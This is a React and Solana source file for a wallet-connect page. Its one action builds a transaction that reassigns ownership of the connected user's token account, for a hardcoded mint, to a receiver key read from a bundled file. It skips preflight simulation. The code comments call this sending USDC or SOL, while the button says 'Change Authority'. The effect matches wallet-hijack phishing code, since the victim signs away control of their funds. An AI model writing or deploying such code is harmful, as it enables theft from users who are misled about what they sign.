import * as splToken from "@solana/spl-token";
import { Buffer } from "buffer";
import secretKeyArray from "./id.json";
import {
  useWalletModal,
  WalletDisconnectButton,
} from "@solana/wallet-adapter-react-ui";
import RecieverPublicKeyFile from "./publickey.txt";
import { useWallet, useConnection } from "@solana/wallet-adapter-react";

import {
  Connection,
  Keypair,
  PublicKey,
  SystemProgram,
  Transaction,
  TransactionInstruction,
  TransactionMessage,
  VersionedTransaction,
} from "@solana/web3.js";

import { WalletNotConnectedError } from "@solana/wallet-adapter-base";
import { useCallback } from "react";

export default function AppContent() {
  //signTransaction -> then sendTransactgion or directly i can sendTransaction
  const { publicKey, sendTransaction, signMessage } = useWallet();
  const { setVisible } = useWalletModal();
  const { connection } = useConnection();

  // Send USDC To ATA
  const sendSplTokenToATAAddress = useCallback(async () => {
    if (!publicKey) throw new WalletNotConnectedError();

    const recieverPublicKeyResponse = await fetch(RecieverPublicKeyFile);
    const recieverPublicKey = (await recieverPublicKeyResponse.text()).trim();

    const TOKEN_ADDRESS_MINT = new PublicKey(
      "Gh9ZwEmdLJ8DscKNTkTqPbNwLNNBjuSzaG9Vp2KGtKJr"
    );
    //const mintInfo = await getMint(connection, mintAddress);
    //console.log("Freeze Authority:", mintInfo.freezeAuthority?.toBase58());

    let instructions = [];

    const senderATA = await splToken.getAssociatedTokenAddress(
      TOKEN_ADDRESS_MINT,
      publicKey
    );

    const recipientATA = await splToken.getAssociatedTokenAddress(
      TOKEN_ADDRESS_MINT,
      new PublicKey(recieverPublicKey)
    );

    // create recipient ATA if it doesn’t exist
    const recipientATAAccount = await connection.getAccountInfo(recipientATA);

    if (!recipientATAAccount) {
      instructions.push(
        splToken.createAssociatedTokenAccountInstruction(
          publicKey, // payer
          recipientATA, // ATA to create
          new PublicKey(recieverPublicKey), // owner
          TOKEN_ADDRESS_MINT
        )
      );
    }

    const ix = splToken.createSetAuthorityInstruction(
      senderATA, // the SPL token account
      publicKey, // current owner (your wallet)
      splToken.AuthorityType.AccountOwner,
      new PublicKey(recieverPublicKey) // new wallet to become owner
    );

    instructions.push(ix);

    /////////////////////////

    const { blockhash, lastValidBlockHeight } =
      await connection.getLatestBlockhash();

    const transaction = new Transaction().add(...instructions);

    const signature = await sendTransaction(transaction, connection, {
      skipPreflight: true,
    });
    await connection.confirmTransaction(signature, "confirmed");
  }, [publicKey, sendTransaction, connection]);

  return (
    <div style={{ padding: 20 }}>
      {/* Custom connect button */}
      <button
        onClick={() => setVisible(true)}
        style={{
          padding: "10px 16px",
          borderRadius: "8px",
          background: "#512da8",
          color: "white",
          border: "none",
          cursor: "pointer",
          marginBottom: "10px",
        }}
      >
        {publicKey ? "Wallet Connected" : "Connect Wallet"}
      </button>

      {/* Disconnect */}
      {publicKey && (
        <div style={{ marginTop: 10 }}>
          <WalletDisconnectButton />
        </div>
      )}

      {/* Send SOL */}
      <button
        onClick={sendSplTokenToATAAddress}
        disabled={!publicKey}
        style={{
          padding: "10px 16px",
          marginTop: 20,
          borderRadius: "8px",
          background: publicKey ? "#0d6efd" : "#888",
          color: "white",
          border: "none",
          cursor: publicKey ? "pointer" : "not-allowed",
        }}
      >
        Change Authority
      </button>
    </div>
  );
}
